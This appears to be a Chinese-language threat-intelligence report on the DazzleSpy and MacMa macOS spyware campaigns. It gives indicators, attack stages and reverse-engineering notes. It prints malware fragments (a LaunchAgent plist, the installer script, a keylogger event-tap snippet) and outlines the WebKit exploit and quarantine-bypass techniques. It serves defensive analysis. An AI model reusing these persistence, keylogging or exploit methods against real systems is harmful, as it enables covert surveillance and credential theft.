# [APT] OSX DazzleSpy与MacMa水坑投递及伪装Flash安装器诱导授予录音与辅助功能权限窃密案

* **攻击类型**：水坑攻击与社会工程学双轨投递 · 伪装 Adobe Flash 更新安装器 / Safari WebKit 漏洞利用链结合提权与高危隐私权限监控窃密
* **活跃时间与地区**：早期社工伪装版本 `UserAgent 2019` 于 2019 年 9 月编译并最早于 2019 年 12 月 1 日提交至 VirusTotal；水坑漏洞利用版本 `UserAgent 2021` 与 `DazzleSpy` 活跃于 2021 年 9 月 30 日至 11 月 4 日期间（2021 年 11 月由 Google TAG 与 Objective-See 率先披露，2022 年 1 月 25 日由 ESET 进一步公开 DazzleSpy 细节）；主要针对中国香港及亚太地区 macOS 用户
* **涉事软件与样本**：
  * **伪装磁盘映像与社工载体（MacMa 2019 版）**：`install_flash_player_osx.dmg`、内部应用 `SafariFlashActivity.app`（`CFBundleIdentifier` 为 `xxxxx.SafariFlashActivity`，代码签名标识符 `xxxxxx.preexcl-project`，ad-hoc 签名，含开发人员账户字符串 `lifei`、`lxk` 及 `preexcel`、`Mac_Ma`、`Copyright © 2018年 xxxxx`）
  * **水坑站点与利用链域名**：仿冒网站 `fightforhk[.]com`（2021 年 10 月 19 日注册）、被入侵的香港网络电台订阅页 `bc.d100[.]net/Product/Subscription`、漏洞中转域 `amnestyhk[.]org`（路径 `/ss/defaultaa.html`、`/ss/4ba29d5b72266b28.html`、`/ss/mac.js`、`/ss/server.enc`）
  * **恶意家族与核心组件**：
    * `macOS.Macma` / `OSX.CDDS`：`UserAgent`（2019/2021 版）、安装脚本 `SafariFlashActivityinstall`、`client`、`arch`（Core Graphics 截屏）、`at`（主机信息收集）、`kAgent`（键盘记录器）、持久化项 `~/Library/LaunchAgents/com.UserAgent.va.plist`、数据目录 `~/Library/Preferences/UserAgent/lib/Data/` 与工具目录 `~/Library/Preferences/Tools/`
    * `OSX/DazzleSpy`（内部名 `osxrk` v1.1.0，含开发者路径用户名 `wangping`）：`$TMPDIR/airportpaird`、`$HOME/.local/softwareupdate`、`$HOME/Library/LaunchAgents/com.apple.softwareupdate.plist`、`$HOME/.local/security.zip`、`$HOME/.local/security/keystealDaemon`、`$HOME/.local/security/libkeystealClient.dylib`
  * **C2 与外联地址**：DazzleSpy C2 `88.218.192[.]128:5633`（自签名 X.509 CA 证书邮箱 `11@qq.com`，SHA-256 `1F862B89CC5557F8309A6739DF30DC4AB0865668193FDFF70BA93F05D4F8C8B8`）；MacMa 外网 IP 查询接口 `http://cgi1.apnic.net/cgi-bin/my-ip.php`
  * **样本哈希**：
    * **SHA-256（Objective-See / Google TAG）**：`cf5edcff4053e29cb236d3ed1fe06ca93ae6f64f26e25117d68ee130b9bc60c8`（2021 版 `UserAgent`）、`f0b12413c9d291e3b9edd1ed1496af7712184a63c066e1d5b2bb528376d66ebc`（2019 版 `UserAgent`）
    * **SHA-1（SentinelOne）**：`941e8f52f49aa387a315a0238cff8e043e2a7222`（`install_flash_player_osx.dmg`）、`07f8549d2a8cc76023acee374c18bbe31bb19d91`（`UserAgent 2019`）、`000830573ff24345d88ef7916f9745aff5ee813d`（`UserAgent 2021` payload）、`2303a9c0092f9b0ccac8536419ee48626a253f94`（`UserAgent 2021` installer）、`b6a11933b95ad1f8c2ad97afedd49a188e0587d2`（`SafariFlashActivity`）、`31f0642fe76b2bdf694710a0741e9a153e04b485`（`SafariFlashActivity1`）、`f7549ff73f9ce9f83f8181255de7c3f24ffb2237`（`SafariFlashActivityinstall`）、`b2f0dae9f5b4f9d62b73d24f1f52dcb6d66d2f52`（`client`）、`c4511ad16564eabb2c179d2e36f3f1e59a3f1346`（`arch`）、`77a86a6b26a6d0f15f0cb40df62c88249ba80773`（`at`）、`D811E97461741E93813EECD8E5349772B1C0B001`（`kAgent`）
    * **SHA-1（ESET）**：`F3772A23595C0B51AE32D8E7D601ACBE530C7E97`（`mac.js`）、`95889E0EF3D31367583DD31FB5F25743FE92D81D`（LPE Mach-O）、`EE0678E58868EBD6603CC2E06A134680D2012C1B`（`server.enc` 解密后 `OSX/DazzleSpy`）

---

### 攻击链路完整还原（按阶段融合：行为序列 × 真实诱骗原话 × 对应实景截图）

#### 阶段 1：社工伪装 Flash 映像与水坑网站双向接触投递

* **行为序列与强迫交互**：
  1. **分支 A（2019 社工伪装安装器投递 MacMa）**：攻击者制作名为 `install_flash_player_osx.dmg` 的磁盘映像，内嵌伪装成 Safari Flash 插件活动组件的 `SafariFlashActivity.app`，诱导目标用户挂载并点击运行应用以完成所谓插件安装。
  2. **分支 B（2021 水坑网站投递 MacMa / DazzleSpy）**：攻击者一方面注册仿冒站点 `fightforhk[.]com`（主页展示口号文案），另一方面入侵香港网络电台 D100 订阅页面 `bc.d100[.]net/Product/Subscription`，在页面中注入指向 `amnestyhk[.]org/ss/defaultaa.html` 的恶意 `iframe`；访客通过 Safari 浏览上述站点时即被自动检测 macOS 版本（`>= 10.15.2` 则跳转至 `4ba29d5b72266b28.html` 加载 `mac.js`）。
* **真实诱骗原话 / 界面文案**：

> **【仿冒水坑站点主页标语（fightforhk[.]com）】**
> * `"Liberate Hong Kong, the revolution of our times"`（“光复香港，时代革命”）
>
> **【MacMa 2019 伪装 Flash 安装器运行后弹窗】**
> * `SafariFlashActivity.app` 启动后向前台用户弹出中文错误提示框，掩护后台安装脚本静默执行（Objective-See 报告确认弹窗为简体/中文提示语境，未逐字转录全文）。

#### 阶段 2：恶意安装执行与绕过 Gatekeeper 隔离标记

* **行为序列与强迫交互**：
  1. **分支 A（MacMa 社工安装链）**：`SafariFlashActivity.app` 触发 `/Resources/SafariFlashActivityinstall` Bash 脚本获取当前用户名 `$(whoami)` 并执行 `client "$user"`，将 `UserAgent` 主程序部署至 `~/Library/Preferences/UserAgent/lib/UserAgent`，同时在 `~/Library/Preferences/Tools/` 释放 `at`、`arch` 与 `kAgent` 工具，随后通过 `launchctl load` 加载持久化配置 `com.UserAgent.va.plist`。
  2. **分支 B（水坑 Safari RCE + 本地提权链）**：`mac.js` 触发 Safari 14.1 之前版本的 WebKit 漏洞（可能为 `CVE-2021-1789`）在内存中直接加载 Mach-O 提权程序；该程序利用 XNU 本地提权漏洞（`CVE-2021-30869`，调用 `adjust_port_type` 将 Mach 端口类型由 `IKOT_NAMED_ENTRY` 篡改为 `IKOT_HOST_PRIV`）获得 root 权限，从远程下载 `server.enc` 经 AES-128-ECB 与自定义 delta TEA 解密写入 `$TMPDIR/airportpaird`，随后向 `launchd` 发送 Mach 消息**剥离文件的 `com.apple.quarantine` 隔离属性**，从而规避 macOS 对未签名可执行文件弹出的用户确认拦截框，直接以 root 权限启动下一阶段植入物。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体话术。

#### 阶段 3：图形会话驻留并诱导授予麦克风与辅助功能等系统隐私权限

* **行为序列与强迫交互**：
  1. **MacMa 图形会话绑定与隐私权限请求**：`com.UserAgent.va.plist` 显式配置 `<key>LimitLoadToSessionType</key><string>Aqua</string>` 及 `RunAtLoad = true`、`StartInterval = 600`，将程序运行参数设为 `-runMode ifneeded`，并将工作目录切换至 `~/Library/Preferences/UserAgent/lib`。SentinelOne 指出，限定在 `"Aqua"` 图形桌面会话加载是为了确保后门能够弹出或触发系统授权界面，以请求用户授予**麦克风（Microphone）**与**辅助功能（Accessibility）**访问权限。
  2. **DazzleSpy 持久化落地**：DazzleSpy 在水坑利用链完成后将自身主程序 `softwareupdate` 写入 `$HOME/.local/`，并通过 `$HOME/Library/LaunchAgents/com.apple.softwareupdate.plist` 实现持久驻留。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段具体弹窗文案。

#### 阶段 4：全键盘监听、音视频采集、屏幕监控与钥匙串凭据窃取

* **行为序列与强迫交互**：
  1. **MacMa（`OSX.CDDS`）监控与数据搜刮**：
     * `kAgent` 调用 Core Graphics Event Taps（`CFMachPortCreateRunLoopSource` / `CGEventTapEnable`）记录用户在 Spotlight、Finder、Safari、Mail、Messages 等任意文本与密码输入框中的按键内容，按 Unix 时间戳保存为文本文件存放在 `data` 目录；
     * `arch` 调用 `CGWindowListCreateImageFromArray` 执行桌面截屏；2021 版 `UserAgent` 新增音视频采集（AV capture）能力，同时支持音频录制、文件上传下载与终端命令执行；
     * 通过 `http://cgi1.apnic.net/cgi-bin/my-ip.php` 查询受害者公网 IP，并基于 DDS（Data Distribution Service）发布-订阅框架任务指令（`24CDDSScreenCaptureRequest`、`19CDDSTerminalConnect` 等）与 C2 交互。
  2. **DazzleSpy 全功能窃密与远程桌面控制**：
     * 通过硬编码 TLS 双向校验通道（端口 `5633`，内嵌自签名 X.509 证书防中间人 TLS 审计代理截获）与 C2 `88.218.192[.]128:5633` 交换 JSON 指令；
     * 采集硬件 UUID、序列号、SIP 状态、Wi-Fi SSID 与系统时间（转换为 `Asia/Shanghai` 时区）；支持搜索并枚举 `Desktop`、`Downloads`、`Documents` 文件回传；支持远程 Shell、启动/关闭远程屏幕监控会话（`RDP` / `mouseEvent`），并在 macOS < 10.14.4 主机上投放 `keystealDaemon` 与 `libkeystealClient.dylib` 利用 `CVE-2019-8526`（`KeySteal`）导出系统钥匙串凭据。
* **真实诱骗原话 / 界面文案**：原文未披露本阶段面向受害者的提示文案。

---


![阶段 1 实景（本机 macOS 15.8.3 Sequoia 实机交互实拍）：母体释放 com.UserAgent.va.plist 后触发 Sequoia 原生 Background Items Added 通知横幅](../../../../assets/samples/macos/cf5edcff4053_sequoia_ai_step1.png)

![阶段 2 实景（本机 macOS 15.8.3 Sequoia 实机交互实拍）：UserAgent 触发原生 Accessibility Access TCC 挂锁弹窗，与右上角 BTM 后台项通知同框](../../../../assets/samples/macos/cf5edcff4053_sequoia_ai_step2.png)

![阶段 3 实景（本机 macOS 15.8.3 Sequoia 实机交互实拍）：点击 Open System Settings 后直达系统设置 Accessibility 面板，UserAgent 已列队等待开启开关（评测保持关闭未授权）](../../../../assets/samples/macos/cf5edcff4053_sequoia_ai_step3.png)

### 真实样本静态逆向与代码对抗特征

* **MacMa 持久化配置（`~/Library/LaunchAgents/com.UserAgent.va.plist`）**：

```xml
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE plist PUBLIC "-//Apple//DTD PLIST 1.0//EN" ...>
<plist version="1.0">
<dict>
  <key>Label</key>
  <string>com.UserAgent.va</string>
  <key>LimitLoadToSessionType</key>
  <string>Aqua</string>
  <key>ProgramArguments</key>
  <array>
    <string>/Users/user/Library/Preferences/UserAgent/lib/UserAgent</string>
    <string>-runMode</string>
    <string>ifneeded</string>
  </array>
  <key>RunAtLoad</key>
  <true/>
  <key>StartInterval</key>
  <integer>600</integer>
  <key>ThrottleInterval</key>
  <integer>2</integer>
  <key>WorkingDirectory</key>
  <string>/Users/user/Library/Preferences/UserAgent/lib</string>
</dict>
</plist>
```

* **MacMa 安装脚本（`SafariFlashActivity.app/Contents/Resources/SafariFlashActivityinstall`）**：

```bash
#!/bin/bash
user=$(whoami)
dname=`dirname "$0"`
cd "$dname"
./client "$user"

home_dir="$(echo ~)"
launch_dir="$home_dir/Library/LaunchAgents"
launchctl unload "$launch_dir/com.UserAgent.va.plist"
launchctl load "$launch_dir/com.UserAgent.va.plist"
```

* **MacMa 键盘监听核心逻辑（`kAgent` 反编译片段）**：

```c
int sub_1000028f0(int arg0) {
    runLoop = CFRunLoopGetCurrent();
    runLoopSource = CFMachPortCreateRunLoopSource(kCFAllocatorDefault, *g_eventTap, 0x0);
    CFRunLoopAddSource(*runLoop, runLoopSource, kCFRunLoopCommonModes);
    CGEventTapEnable(*g_eventTap, 0x1);
    CFRunLoopRun();
    return 0x0;
}
```

* **MacMa 任务指令与跨平台代码同源特征**：
  * 包含 32 个 `<number>CDDS` 任务字符串，覆盖屏幕捕获（`24CDDSScreenCaptureRequest`、`28CDDSAutoScreenCaptureRequest`）、文件/目录压缩与搜索（`17CDDSZipDirRequest`、`20CDDSReqMacSearchFile`）、远程终端（`19CDDSTerminalConnect`、`17CDDSTerminalInput`）及卸载清理（`20CDDSUninstallRequest`、`20CDDSClearDataRequest`）。
  * 2019 版 `SafariFlashActivity` 残留历史开发痕迹（2015 年 El Capitan 11.2 beta `15C43` 构建环境、`lifei` 与 `lxk` 两套账户路径、`UpdateHelper` 目标路径 `/Users/%s/Library/Safari/Safari.app/Contents/MacOS/UpdateHelper`），2021 版已清除相关字符串；二进制中 `CDDS`、`Octstr2Dec`、`Dec2Octstr` 字符串与部分关联 ELF 共享库及 Android `Shedun` 安装器存在代码复用关联。
* **DazzleSpy 反检测与 WebKit 内存利用机制**：
  * WebKit 漏洞利用通过枚举对象属性时将属性改写为 `getter` 函数，诱使 JIT 编译代码误判并把 `GetterSetter` 对象指针通过 `Object()` 强制转换为 `Symbol`，借 Release 版移除 `ASSERT` 宏的窗口期与 `Capstone.js` 实现 `addrof` 与 `fakeobj` 原语，绕过 `Gigacage` 并在内存中直接解析 `dlopen`/`dlsym` 加载提权 Mach-O。
  * C2 通道强制校验内嵌自签名 CA 证书，拒绝通过 TLS 审计代理建立连接；支持 `restart` 命令清理 `fsck_hfs.log` 与应用日志。

---

### 来源清单（权威网页 + 真实样本归档）

* **权威网页报告**：
  * [Infect If Needed | A Deeper Dive Into Targeted Backdoor Macma - SentinelOne](https://www.sentinelone.com/labs/infect-if-needed-a-deeper-dive-into-targeted-backdoor-macos-macma)
  * [Watering hole deploys new macOS malware, DazzleSpy, in Asia - ESET WeLiveSecurity](https://www.welivesecurity.com/2022/01/25/watering-hole-deploys-new-macos-malware-dazzlespy-asia)
  * [Analyzing DazzleSpy and MacMa - Objective-See](https://objective-see.org/blog/blog_0x69.html)
* 本机断网隔离 macOS 15.8.3 Sequoia（x86_64 KVM）AI 视觉交互实拍取证：`样本总库_All_Samples/runtime_screenshots/macos_live/cf5edcff4053_sequoia_ai_step1..3.png`
